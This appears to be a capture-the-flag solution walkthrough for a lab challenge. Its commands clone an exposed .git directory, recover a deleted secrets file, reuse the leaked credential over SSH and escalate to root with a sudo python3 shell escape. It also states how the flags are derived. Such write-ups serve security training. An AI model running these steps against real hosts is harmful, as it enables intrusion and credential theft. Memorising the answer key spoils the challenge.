# Cloudbreak Pipeline — Gitleak — live-platform walkthrough

Verified 2026-12-17 against a real orchestrator-provisioned instance
(docker backend): all 10 real flags obtained via genuine exploitation,
no shortcuts. No bugs found — nothing needed fixing.

```
curl http://<host>:<web_port>/                 # Flag 1
curl http://<host>:<web_port>/status.html       # Flag 2
curl http://<host>:<web_port>/robots.txt        # Flag 3 + hint: /.git/ is exposed

curl http://<host>:<web_port>/.git/HEAD         # confirms a real exposed .git (starts "ref:")
git clone http://<host>:<web_port>/.git/ leak   # real clone over the exposed dumb-HTTP .git
cd leak && git log --all --oneline              # find the commit that removed secrets.yml
git show <commit>^:secrets.yml                  # Flag 4 + leaked deploy credential + hint: /admin-x7f3/panel.html

curl http://<host>:<web_port>/admin-x7f3/panel.html   # Flag 5

ssh <recovered-user>@<host> -p <ssh_port>   # credential reuse from secrets.yml
cat user.txt        # Flag 6
cat notes.txt        # Flag 7 + points at sudo python3
sudo -l              # -> /usr/bin/python3
sudo python3 -c 'import os; os.system("/bin/sh")'
cat /var/log/deploy-audit.log                 # Flag 8 (root-only, via python3 GTFOBins escape)
cat /root/decommission_notes.txt /root/root.txt   # Flags 9-10
```

Every flag value matches `HMAC-SHA256(team_secret, "cloudbreak-beginner-gitleak:<n>")[:10]`
wrapped `HLC{...}`, confirming it validates against the real platform's
`ctf-platform/app/flags.py:expected_flag()`.
